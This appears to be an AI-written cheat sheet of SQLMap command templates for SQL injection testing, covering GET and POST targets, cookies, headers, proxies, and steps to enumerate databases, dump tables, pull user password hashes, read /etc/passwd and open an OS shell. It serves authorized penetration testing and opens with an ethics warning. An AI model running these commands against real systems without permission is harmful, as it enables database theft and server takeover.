# 🧪 SQLMap Command Templates with Guidance

> **Ethics & legality:** Only run SQLMap against systems you own or have explicit permission to test. Unauthorized scanning or exploitation is illegal and unethical.

---

## 1. Basic GET request

Use when the URL has a query string like `?id=5`.

* `<param>` = name of the parameter (e.g., `id`, `product_id`)
* `<value>` = typical value (e.g., `1`, `5`, `admin`)
* `<URL>` = full URL including parameter

```bash
python sqlmap.py -u "http://<target>/<page>.php?<param>=<value>" --batch
```

Example:

```bash
python sqlmap.py -u "http://example.com/item.php?id=5" --batch
```

## 2. POST request with data

Use when the endpoint accepts form data. Replace field names and values accordingly.

```bash
python sqlmap.py -u "http://<target>/<endpoint>" --data="<param1>=<value1>&<param2>=<value2>" --batch
```

Example:

```bash
python sqlmap.py -u "http://example.com/login" --data="username=admin&password=123" --batch
```

## 3. With cookies

Use when the site requires authentication or session tracking.

```bash
python sqlmap.py -u "http://<target>/<page>" --cookie="<cookie1>=<value1>; <cookie2>=<value2>" --batch
```

## 4. With custom headers

Use when you need to spoof headers like `User-Agent` or `Referer`.

```bash
python sqlmap.py -u "http://<target>/<page>" --headers="User-Agent: <UA>; Referer: <referer>" --batch
```

## 5. With proxy (e.g., Burp Suite)

Route traffic through a proxy for inspection.

```bash
python sqlmap.py -u "http://<target>/<page>" --proxy="http://127.0.0.1:8080" --batch
```

## 6. Enumerate databases

Use after confirming SQL injection exists. Target the vulnerable parameter.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --dbs --batch
```

## 7. Enumerate tables from a specific DB

Replace `<database_name>` with the name found from `--dbs`.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" -D "<database_name>" --tables --batch
```

## 8. Dump data from a specific table

Replace `<table_name>` with the table discovered from `--tables`.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" -D "<database_name>" -T "<table_name>" --dump --batch
```

## 9. Use higher risk and level for deeper testing

Use when basic tests don't reveal injection — increases the suite of payloads and techniques.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --risk=3 --level=5 --batch
```

## 10. Test all parameters in a POST body

Use when multiple form fields might be vulnerable. `--level=5` and `--risk=3` increase thoroughness.

```bash
python sqlmap.py -u "http://<target>/<endpoint>" --data="<full POST body>" --level=5 --risk=3 --batch
```

Example:

```bash
python sqlmap.py -u "http://example.com/register" --data="email=test@example.com&name=admin&role=user" --level=5 --risk=3 --batch
```

---

### Quick tips

* Use `--batch` for non-interactive runs; omit it if you want to answer prompts manually.
* Add `--technique=BEUSTQ` to limit or prefer certain injection types (B: boolean, E: error, U: UNION, S: stacked, T: time, Q: inline query).
* Use `--threads` to control parallel requests; be cautious to avoid DoS.
* When testing authenticated areas, use both `--cookie` and `--auth-type`/`--auth-cred` as needed.
* Review results carefully and responsibly; do not exfiltrate or publish data without authorization.

If you'd like additions (e.g., Burp integration examples, proxy auth, or advanced flags), tell me which and I'll add it.

---

## Additional basic, substitutable examples

Below are short, copy-paste friendly examples focused on common, beginner-friendly actions — listing databases, fingerprinting, enumerating tables/columns/users, reading files, and getting a shell. Replace placeholders (`<target>`, `<page>`, `<param>`, `<value>`, `<database>`, `<table>`, `<column>`, `<username>`, `<filepath>`) before running.

### Fingerprint the target DBMS

Discover which database management system is running.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --fingerprint --batch
```

### List databases (shorthand)

Quickly enumerate the available databases.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --dbs --batch
```

### Show current database

Get the name of the current database the DB session is using.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --current-db --batch
```

### List tables in a specific database

Replace `<database>` with a name discovered from `--dbs`.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" -D "<database>" --tables --batch
```

### List columns for a table

Replace `<table>` with a table name discovered from `--tables`.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" -D "<database>" -T "<table>" --columns --batch
```

### Dump specific columns from a table

Dump only the columns you need (safer and faster than full `--dump`).

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" -D "<database>" -T "<table>" -C "<column1>,<column2>" --dump --batch
```

### Dump an entire table

```
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" -D "<database>" -T "<table>" --dump --batch
```

### Enumerate users and password hashes (if available)

Common for MySQL/Postgres where user tables exist.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --users --passwords --batch
```

### Read a file from the server (if DB user can read files)

Useful for `/etc/passwd`, config files, or app files (Linux example):

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --file-read="/etc/passwd" --batch
```

### Get an interactive OS shell (when possible)

This is powerful and should only be attempted with permission. It may require `--os-shell` or `--os-pwn`. Use with caution.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --os-shell
```

### Execute a single SQL query and show results

Run a custom SQL query and display the output.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --sql-query="SELECT user(), database();" --batch
```

### Use a proxy and verbose output for troubleshooting

Helpful when you want to inspect requests in Burp or see verbose debugging info.

```bash
python sqlmap.py -u "http://<target>/<page>?<param>=<value>" --proxy="http://127.0.0.1:8080" -v 3
```

### Notes & substitution guide

* Replace `?<param>=<value>` with the actual query parameter that the application expects.
* When testing forms (POST), use `--data="..."` instead of including the parameter in the URL.
* `--batch` suppresses interactive prompts; useful for scripts but remove it if you want to inspect choices.
* If results are noisy or slow, lower `--level` and `--risk` or target specific `--technique` values.

If you want, I can add a small table of the most common placeholders and a one-line explanation next to each, or generate ready-to-run examples for GET vs POST forms for three common site patterns (product page, login form, search). Which would you prefer?
